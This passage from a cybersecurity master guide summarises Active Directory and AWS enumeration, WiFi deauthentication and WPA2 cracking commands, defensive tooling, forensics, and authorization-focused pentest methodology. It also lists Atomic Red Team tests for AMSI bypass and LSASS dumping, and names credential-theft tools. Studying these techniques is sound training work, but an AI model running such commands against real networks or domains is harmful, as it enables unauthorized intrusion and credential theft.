powershell -ep bypass -c ". .\PowerView.ps1; Get-DomainUser"

# Enumerate domain users
net user /domain

# Enumerate domain groups
net group /domain
```
---
> 📁 **Full Reference:** [Active Directory - Attacks & Defense](Tradecraft/active-directory.md) · [Active Directory Checklist](Checklists/ActiveDirectory.md)
> covers BloodHound/SharpHound, Kerberoasting, AS-REP roasting, Golden/Silver/Diamond tickets,
> DCSync, ACL abuse, GPO abuse, domain persistence, and the full hardening checklist.

[Return to Table of Contents](#master-table-of-contents)

---

### Cloud Security & Exploitation

> [!NOTE]
> **Canonical reference:** the dedicated [Cloud/](Cloud/README.md) section covers
> AWS, Azure/Entra ID, and GCP in depth (misconfigurations, attack surface,
> hardening). This section is a summary.

#### AWS Enumeration
```bash
# List S3 buckets
aws s3 ls

# Check for public buckets
aws s3 ls s3://bucket-name --no-sign-request

# Enumerate EC2 instances
aws ec2 describe-instances
```

[Return to Table of Contents](#master-table-of-contents)

---

### Mobile Device Security

Mobile app assessment runs on a controlled test device or emulator, in roughly the OWASP MASTG order: reconnaissance of the app package, static analysis (for Android, `apktool` decodes resources and smali and `jadx` decompiles to Java), dynamic analysis with ADB and instrumentation such as objection, and HTTPS proxying within the written scope. `adb devices -l` and `adb shell` work on any authorized device with USB debugging enabled. An app's private data under `/data/data/<package>/` is not readable from a normal shell: it needs root or `run-as` on a debuggable test build.

The [Mobile/](Mobile/README.md) section holds the toolchain, [ADB basics](Mobile/README.md#adb-basics), the Android and iOS methodology, and a developer-side [Secure Mobile App Design (Defender Checklist)](Mobile/README.md#-secure-mobile-app-design-defender-checklist).

**Canonical reference:** [Mobile Security: Testing Methodology Overview](Mobile/README.md#-testing-methodology-overview) — this section is a summary.

[Return to Table of Contents](#master-table-of-contents)

---

### IoT & Hardware Hacking

Firmware analysis starts from an authorized dump, such as an SPI flash read with `flashrom` (read at least twice with matching hashes) or a vendor update image. Offline triage then runs a Binwalk signature scan (`binwalk firmware.bin`), extraction (`binwalk -e firmware.bin`), a string and file-system review (for example `strings firmware.bin | grep -i password`), and disassembly in Ghidra. A signature match is a hypothesis, Binwalk options differ between the 2.x releases and the v3 Rust rewrite, and any credential found is sensitive evidence to redact in reports.

[HardwareHacking/](HardwareHacking/README.md) covers concepts, safety, equipment, and device setup. [SPECIALIZED_TOPICS_GUIDE.md Part II](SPECIALIZED_TOPICS_GUIDE.md#part-ii-hardware-hacking) covers technique depth: threat modeling, debug interfaces, and runnable commands.

**Canonical reference:** [Firmware Dump Triage (binwalk & strings)](HardwareHacking/Chapter2.md#firmware-dump-triage-binwalk--strings) — this section is a summary.

[Return to Table of Contents](#master-table-of-contents)

---

### Wireless Network Security

#### WiFi Attacks
```bash
# Monitor mode
airmon-ng start wlan0

# Capture handshake
airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon

# Deauth clients
aireplay-ng -0 10 -a AA:BB:CC:DD:EE:FF wlan0mon

# Crack WPA2 (airodump-ng -w capture writes capture-01.cap, capture-02.cap, ...)
aircrack-ng -w rockyou.txt capture-01.cap
```

[Return to Table of Contents](#master-table-of-contents)

<a id="part-vii-defensive-security"></a>
## 🛡️ Part VII: Defensive Security

### Complete Network Hardening

#### VPN Setup - WireGuard
```bash
# Install WireGuard
apt-get install wireguard

# Generate keys
wg genkey | tee privatekey | wg pubkey > publickey

# Start VPN
wg-quick up wg0
```

[Return to Table of Contents](#master-table-of-contents)

---

### Firewall Configuration

#### iptables Basics
```bash
# View rules
iptables -L -v -n

# Block IP
iptables -A INPUT -s 192.168.1.100 -j DROP

# Allow SSH
iptables -A INPUT -p tcp --dport 22 -j ACCEPT

# Save rules (the /etc/iptables/rules.v4 path is loaded at boot by the iptables-persistent /
# netfilter-persistent package; on current Debian/Kali, `iptables` is the iptables-nft backend)
iptables-save > /etc/iptables/rules.v4
```

[Return to Table of Contents](#master-table-of-contents)

---

### Intrusion Detection With Snort

```bash
# Install Snort (Kali's `snort` package is Snort 3.x)
apt-get install snort

# Run Snort 3 (Lua configuration; alert to stdout in fast format)
snort -c /etc/snort/snort.lua -i eth0 -A alert_fast

# Legacy Snort 2.x syntax (snort.conf), for older installations only:
# snort -A console -q -c /etc/snort/snort.conf -i eth0
```

[Return to Table of Contents](#master-table-of-contents)

---

### Security Monitoring With OSSEC / Wazuh

OSSEC is the original open-source host-based IDS project and still publishes releases (for example, ossec-hids 4.5.0 in November 2026). **Wazuh is a separately developed fork** — same core detection lineage (file integrity monitoring, log analysis, rootkit detection), plus a modern web UI, agent management, and compliance dashboards that plain OSSEC does not provide.

For a full deployment guide (server install, agent enrollment, FIM, active response, compliance modules), see **[IncidentResponse/SIEM/wazuh.md](IncidentResponse/SIEM/wazuh.md)**.

If you specifically need vanilla OSSEC (e.g. an existing OSSEC deployment you're maintaining, not starting fresh):

```bash
# Start OSSEC
/var/ossec/bin/ossec-control start

# Check status
/var/ossec/bin/ossec-control status
```
---
> 📁 **Deep Dive:** [Network Detection & Packet Analysis](Tradecraft/network-detection.md)
> covers Zeek, Suricata, Wireshark, pktmon, Defender for Endpoint KQL, C2 beacon
> detection scripts, DNS tunneling/DGA detection, and full NSM stack setup.

---

### Incident Response

#### Incident Response Process
1. **Preparation** - Have IR plan ready
2. **Identification** - Detect and confirm incident
3. **Containment** - Limit damage
4. **Eradication** - Remove threat
5. **Recovery** - Restore systems
6. **Lessons Learned** - Post-incident review

[Return to Table of Contents](#master-table-of-contents)

<a id="part-viii-specialized-skills"></a>
## 🗂️ Part VIII: Specialized Skills

### Malware Types & Detection

#### Common Malware Categories
- **Virus** - Replicates by modifying programs
- **Worm** - Self-replicating network spreader
- **Trojan** - Disguised malicious software
- **Ransomware** - File encryption extortion
- **Spyware** - Activity monitoring
- **Rootkit** - System-level hiding
- **Keylogger** - Keystroke recording

---
> 📁 **Deep Dive:** [AV/EDR Evasion - Detection & Defense](Tradecraft/av-edr-evasion.md)
> covers FLARE VM, REMnux, Volatility 3, PE-sieve, Moneta, CyberChef, and Sysinternals
> for Windows and Linux malware analysis, plus recognition patterns for all major
> evasion techniques (AMSI bypass, ETW tampering, process injection, sleep obfuscation).

[Return to Table of Contents](#master-table-of-contents)

---

### Digital Forensics

#### Forensic Data Acquisition

Acquire media only under documented authority and chain of custody. A live source can change during acquisition, so prefer an approved, powered-down source and a validated hardware write blocker when practical. Record the source make/model, serial number, capacity, condition, acquisition time, operator, tool/version, and any limitations.

Before acquisition, verify the source identity against the case record and confirm the evidence destination is new, access-controlled, and has sufficient space. Use a validated forensic acquisition tool with the source and destination explicitly selected; never point an acquisition at an uncertain device or overwrite an existing evidence image. Preserve the original image and analyze a separate read-only working copy.

Compute a SHA-256 checksum for the resulting image and record it in the evidence manifest. Use legacy hashes only when a documented compatibility requirement calls for them; MD5 is not a collision-resistant integrity choice. A checksum helps detect later changes but does not prove the acquisition itself was complete or correct.

```bash
# Example: checksum a known evidence image without changing it
sha256sum -- "/cases/CASE001/images/disk-001.dd"
```

```mermaid
flowchart LR
    Source[Verified source media] --> Blocker[Write-protected acquisition]
    Blocker --> Image[New evidence image]
    Image --> Hash[SHA-256 and custody manifest]
    Image --> Working[Separate read-only working copy]
    Working --> Analysis[Forensic analysis]
```

[Return to Table of Contents](#master-table-of-contents)

---

### Reverse Engineering

#### Disassembly Tools
- Ghidra
- IDA Pro
- radare2
- Binary Ninja
- Hopper

[Return to Table of Contents](#master-table-of-contents)

---

### Social Engineering Defense

#### Common Social Engineering Tactics
- **Pretexting** - Fabricated scenarios
- **Baiting** - Enticing offers
- **Quid Pro Quo** - Service exchange
- **Tailgating** - Unauthorized physical access
- **Vishing** - Voice phishing
- **Smishing** - SMS phishing

[Return to Table of Contents](#master-table-of-contents)

<a id="part-ix-automation--tooling"></a>
## 🛠️ Part IX: Automation & Tooling

### Python Automation Scripts

For Python fundamentals see [Python for Security Professionals](#python-for-security-professionals); for advanced security Python see the [Python Pen Testing Cheat Sheet](Documentation/python.md#python-pen-testing-cheat-sheet).

#### File System Automation
```python
import os
import shutil
from pathlib import Path

def organize_files(directory):
    """Organize files into subdirectories by extension"""
    for file in Path(directory).glob('*.*'):
        if file.is_file():
            extension = file.suffix[1:]
            dest_dir = Path(directory) / extension
            dest_dir.mkdir(exist_ok=True)
            shutil.move(str(file), str(dest_dir / file.name))
```

[Return to Table of Contents](#master-table-of-contents)

---

### Custom Tool Development

#### Creating Security Tools
- Identify need/gap in existing tools
- Design tool architecture
- Implement core functionality
- Add error handling
- Create documentation
- Test thoroughly
- Share with community

[Return to Table of Contents](#master-table-of-contents)

---

### CI/CD For Security

#### Security In DevOps Pipeline
- Static Application Security Testing (SAST)
- Dynamic Application Security Testing (DAST)
- Software Composition Analysis (SCA)
- Container scanning
- Infrastructure as Code (IaC) scanning
- Secret scanning

**Canonical reference:** [SBOM & dependency analysis](ContainerSecurity/sbom-and-dependency-analysis.md) for SCA and container scanning, and [CI/CD threat model & GitHub Actions](ContainerSecurity/ci-cd-threat-model-and-github-actions.md) for pipeline hardening — this section is a summary.

[Return to Table of Contents](#master-table-of-contents)

<a id="part-x-professional-practice"></a>
## 🏋️ Part X: Professional Practice

### Penetration Testing Methodology

> [!NOTE]
> **Canonical operational procedure:** this section is the repository's methodology summary hub.
> The step-by-step procedure lives in three playbooks:
> [Wireless & Network Security Audit Playbook](PlayBooks/NetworkAuditPlayBook.md) (pre-engagement checklist,
> legal documents, threat modeling, testing procedures, evidence standards, severity and report structure),
> [Assessment Findings Lifecycle](PlayBooks/assessment-findings-lifecycle.md) (finding tracking, remediation, retest and closure)
> and [Staged Security Assessment Integration Blueprint](PlayBooks/assessment-service-integration-map.md)
> (workflow stages and source-backed procedures). The authorization-first lifecycle diagram is in
> [Ethical Hacking Phases](cybersecurity_cliff_notes.md#ethical-hacking-phases).

#### Pre-Engagement Phase
1. **Objectives** - Define what is being tested and what question the client needs answered
2. **Scope Definition** - Define targets and boundaries: IP ranges, domains, and systems explicitly in and out of scope
3. **Rules of Engagement** - Establish testing parameters: testing windows and blackout periods, client contacts, permitted methods and constraints, and stop conditions
4. **Legal Authorization** - Get written permission: a signed Statement of Work (SOW), the Rules of Engagement (ROE) document, an Authorization to Test letter, and an NDA/liability waiver
5. **Communication Plan** - Set up contact procedures, including emergency contacts and documented emergency stop procedures

A prior approval does not automatically authorize new targets, new methods, or retesting; obtain renewed written approval for each. See [Section 1: Pre-Engagement Checklist](PlayBooks/NetworkAuditPlayBook.md#section-1-pre-engagement-checklist).

#### Testing Phases
1. **Information Gathering** - OSINT and reconnaissance: passive collection first, then approved active reconnaissance such as DNS enumeration and subdomain discovery; social media profiling only when explicitly in scope
2. **Threat Modeling** - Identify the assets that matter most, determine realistic threats, assess known or suspected vulnerabilities, and prioritize risks so test order and depth follow business risk rather than tool output ([threat modeling](PlayBooks/NetworkAuditPlayBook.md#threat-modeling-before-active-testing))
3. **Vulnerability Assessment** - Identify weaknesses with automated scanners (for example OpenVAS/Greenbone Community Edition or Nessus) plus manual checks and configuration review; tool output is evidence to validate, not a verdict by itself
4. **Exploitation** - Verify vulnerabilities and gain only approved initial access, avoid damage, and document every attempt
5. **Post-Exploitation** - Assess access and impact: privilege escalation, lateral movement, simulated (never real) data exfiltration, and persistence only if explicitly authorized and then removed; covering tracks is documented, never performed (do not clear logs)
6. **Reporting** - Document findings and recommendations, then track remediation and approved retests through [closure](PlayBooks/assessment-findings-lifecycle.md#end-to-end-case-process)

The phase-to-procedure mapping is in [Engagement Phases at a Glance](PlayBooks/NetworkAuditPlayBook.md#engagement-phases-at-a-glance). Its planning-to-reporting structure follows [NIST SP 800-115](https://csrc.nist.gov/pubs/sp/800/115/final).

<a id="reporting-and-severity"></a>
#### Reporting & Severity

Recommended report section order:

1. **Introduction** - Scope, methodology, and testing limitations
2. **Executive Summary** - High-level findings, business impact, overall risk ratings, and key recommendations for leadership
3. **Technical Findings** - Detailed, verified vulnerabilities organized by severity, each with reproduction steps, screenshots/evidence, remediation steps, and a CVSS score and vector where applicable
4. **Risk Assessment** - Severity ratings and business context
5. **Recommendations** - Prioritized remediation steps
6. **Conclusion** - Summary and next steps, including any approved retest

Methodology details (tools with versions, procedures, timeline, limitations) and appendices (detailed findings, sanitized tool output and raw data) complete the report. A fill-in template is in [Report Writing](#report-writing); the full set of validated templates is in [Report Templates](Templates/README.md).

Severity bands for software and hardware vulnerabilities follow the CVSS qualitative scale; prefer CVSS v4.0 for new findings and include the vector string:

| Severity | CVSS score | Typical examples |
| --- | --- | --- |
| Critical | 9.0-10.0 | Unauthenticated remote code execution, complete system compromise |
| High | 7.0-8.9 | Authenticated RCE, critical data exposure, weak wireless encryption |
| Medium | 4.0-6.9 | Information disclosure, missing security controls, outdated software |
| Low | 0.1-3.9 | Minor misconfigurations |
| Informational | - | No immediate risk; best-practice recommendations |

Severity is a scored rating, not a measure of how easy a flaw is to exploit. For control gaps that are not vulnerabilities, use a qualitative rating and explain the rationale. Remediation timelines and the finding template are in [7.1 Vulnerability Classification](PlayBooks/NetworkAuditPlayBook.md#71-vulnerability-classification) and [7.3 Report Structure](PlayBooks/NetworkAuditPlayBook.md#73-report-structure).

**Canonical reference:** [Wireless & Network Security Audit Playbook](PlayBooks/NetworkAuditPlayBook.md#section-1-pre-engagement-checklist) — this section is a summary.

[Return to Table of Contents](#master-table-of-contents)

---

### Report Writing

The template below is a minimal counts-only outline. The maintained versions in [Templates/](Templates/README.md) add document control, scope, methodology, CVSS v4.0 vectors, remediation tracking, retest records and filled examples; CI checks their structure and CVSS vector grammar, not their content.

**Canonical reference:** [Executive Summary Template](Templates/executive-summary.md) — this section is a summary.

#### Executive Summary Template
```markdown
# Executive Summary

## Overview
[Brief description of engagement]

## Scope
[Systems tested]

## Key Findings
- [Number] Critical vulnerabilities
- [Number] High vulnerabilities
- [Number] Medium vulnerabilities

## Risk Rating
Overall Risk: [Critical/High/Medium/Low]

## Recommendations
1. [Priority 1 recommendation]
2. [Priority 2 recommendation]
```

[Return to Table of Contents](#master-table-of-contents)

---

### Legal & Ethical Considerations

#### Legal Framework
- **CFAA (United States):** 18 U.S.C. § 1030 defines specific computer-related offenses; whether conduct meets a provision depends on its elements and the facts. [Read the current statute](https://uscode.house.gov/us/usc/t18/s1030/).
- **GDPR (EU):** Where it applies, the General Data Protection Regulation governs processing of personal data and sets duties for controllers and processors. [Read Regulation (EU) 2016/679](https://eur-lex.europa.eu/eli/reg/2016/679/oj/eng).
- **Authorization:** Obtain written authorization and document scope before a professional assessment. Treat this as a required engagement safeguard; specific legal requirements depend on the activity and jurisdiction.
- **Scope and reporting:** Stay within the approved scope, protect collected data, and report findings through the agreed disclosure process.

#### Responsible Disclosure
1. Discover vulnerability
2. Verify the issue
3. Document thoroughly
4. Contact vendor privately
5. Allow time to fix (90 days)
6. Coordinate public disclosure

[Return to Table of Contents](#master-table-of-contents)

<a id="part-xi-tradecraft-reference"></a>
## 📚 Part XI: Tradecraft Reference

<a id="overview"></a>
### 🧭 Overview

Operational tradecraft reference covering C2 frameworks, evasion techniques, living-off-the-land,
OSINT methodology, network detection, and Active Directory - structured for both red team and blue
team practitioners. Each file covers offensive technique context alongside detection, hunting, and
defensive hardening guidance.

#### Contents

| File | Coverage | MITRE ATT&CK |
|---|---|---|
| [C2 Frameworks](Tradecraft/c2-frameworks.md) | Cobalt Strike, Sliver, Havoc, malleable C2, redirectors, JA3 detection | TA0011 |
| [AV/EDR Evasion](Tradecraft/av-edr-evasion.md) | Static evasion, AMSI, ETW, API hooks, syscalls, injection, FLARE VM, REMnux, Volatility | TA0005 |
| [LOLBins / LOLBAs](Tradecraft/lolbins-lolbas.md) | certutil, mshta, regsvr32, wmic, bitsadmin, comsvcs.dll, Sigma rules, ASR/WDAC | TA0002, TA0005, TA0008 |
| [OSINT & Threat Intel](Tradecraft/osint-threat-intel.md) | Maltego, SpiderFoot, Shodan, amass, trufflehog, MISP, OpenCTI, IOC lifecycle | TA0043 |
| [Network Detection](Tradecraft/network-detection.md) | Zeek, Suricata, Wireshark, pktmon, Defender for Endpoint KQL, beacon detection, DNS tunneling | TA0010, TA0011 |
| [Active Directory](Tradecraft/active-directory.md) | BloodHound, Kerberoasting, Golden/Silver/Diamond tickets, DCSync, domain persistence, hardening | TA0006, TA0004, TA0008, TA0003 |

#### Analysis Environment Quick Reference

**Windows (FLARE VM)**

> FLARE VM's upstream installer currently requires an Unrestricted execution policy. Apply its documented setup only in a fresh, disposable analysis VM; record and restore the pre-install policy during cleanup. Do not weaken policy on a personal or production workstation. See the [official FLARE VM setup guide](https://github.com/mandiant/flare-vm#installation).

```powershell
# Install FLARE VM on clean Windows 10/11 VM
# https://github.com/mandiant/flare-vm
# FLARE VM's current installer documents an Unrestricted execution-policy prerequisite.
# Use only inside a fresh, disposable malware-analysis VM. Record the existing policy,
# follow the official project setup steps, then restore the policy as part of VM cleanup.
# Do not apply this setting on a personal or production workstation.
.\install.ps1
# Default config.xml includes (among many others): x64dbg, Ghidra, PE-bear,
#   Explorer Suite (CFF Explorer), Sysinternals (Procmon), System Informer
#   (successor to Process Hacker), Regshot, FakeNet-NG, CyberChef, dnSpyEx,
#   de4dot-cex, Wireshark. The package list changes; check config.xml upstream.
```

**Linux (REMnux)**
```bash
# Install REMnux on Ubuntu (see docs.remnux.org for the current SHA256 to verify)
curl -O https://REMnux.org/remnux
chmod +x remnux && sudo mv remnux /usr/local/bin
sudo remnux install
# Installs: Volatility 3, YARA, Ghidra, radare2/Cutter, oledump, pdf-parser,
#           NetworkMiner, Wireshark, FakeNet-NG, inetsim
```

**Memory Forensics (Volatility 3)**
```bash
pip3 install volatility3   # on Kali/Debian, install inside a venv or with pipx (externally managed Python)
 
# A pip install provides the `vol` command; from a git checkout use `python3 vol.py` instead
vol -f memory.dmp windows.pslist        # process list
vol -f memory.dmp windows.malware.malfind   # injected code (older releases: windows.malfind)
vol -f memory.dmp windows.netscan       # network connections
vol -f memory.dmp windows.malware.hollowprocesses   # older releases: windows.hollowprocesses
```

**Key Detection Tools**
```text
PE-sieve    - scan running processes for injection/hollowing (Windows)
Moneta      - in-memory IOC scanner (Windows)
Zeek        - protocol log generation from PCAP or live (Linux primary)
Suricata    - IDS/IPS rules engine (Windows + Linux)
pktmon      - built-in Windows packet capture (Win10 2004+)
Sysmon      - extended Windows event telemetry
Sigma       - cross-platform detection rule format
CyberChef   - decode obfuscated payloads (browser / cross-platform)
```

#### Purple Team Validation
```powershell
# Install Atomic Red Team
Install-Module -Name invoke-atomicredteam,powershell-yaml -Scope CurrentUser
 
# Key test mappings to Tradecraft files:
Invoke-AtomicTest T1685       # AMSI bypass          → av-edr-evasion.md (was T1562.001)
Invoke-AtomicTest T1055       # Process injection     → av-edr-evasion.md
Invoke-AtomicTest T1218       # LOLBin execution      → lolbins-lolbas.md
Invoke-AtomicTest T1003.001   # LSASS dump           → active-directory.md
Invoke-AtomicTest T1558.003   # Kerberoasting        → active-directory.md
Invoke-AtomicTest T1071.004   # DNS C2               → network-detection.md
```

[Return to Table of Contents](#master-table-of-contents)

<a id="appendices"></a>
## 📌 Appendices

### Essential Tools Reference

#### Reconnaissance Tools
- nmap - Network scanner
- masscan - Fast port scanner
- theHarvester - OSINT gathering
- Shodan - Internet device search
- Maltego - OSINT visualization

#### Exploitation Tools
- Metasploit - Exploitation framework
- [sqlmap](WebAppSecurity/sqlmap-guide.md) - SQL injection
- BeEF - Browser exploitation
- Responder - Credential capture

#### Post-Exploitation Tools
- Mimikatz - Credential dumping
- BloodHound - AD analysis
- PowerSploit - PowerShell toolkit (archived upstream; no longer maintained)
- Empire - Post-exploitation framework (maintained by BC Security; the original project is archived)

### Common Ports Reference
```text
21    - FTP
22    - SSH
23    - Telnet
25    - SMTP
53    - DNS
80    - HTTP
110   - POP3
143   - IMAP
443   - HTTPS
445   - SMB
3306  - MySQL
3389  - RDP
```

---

**END OF FIXED CYBERSECURITY MASTER GUIDE**

*This comprehensive guide has been corrected with working internal navigation links.*

<a id="related-files"></a>
## 📎 See Also

- [README.md](README.md) - Repo index
- [START_HERE.md](START_HERE.md) - Navigation guide for all sections
- [ENHANCED_MASTER_GUIDE.md](ENHANCED_MASTER_GUIDE.md) - Enhanced version with PNWC operational experience
- [SPECIALIZED_TOPICS_GUIDE.md](SPECIALIZED_TOPICS_GUIDE.md) - Specialized domains supplement
- [cybersecurity_cliff_notes.md](cybersecurity_cliff_notes.md) - Quick command reference companion

---

<!-- guide-footer -->
[Master Index](./README.md) | [Start Here](./START_HERE.md) | [Documentation Index](./DOCUMENTATION_INDEX.md) | [Legal Notice](./LEGAL.md)
<!-- /guide-footer -->
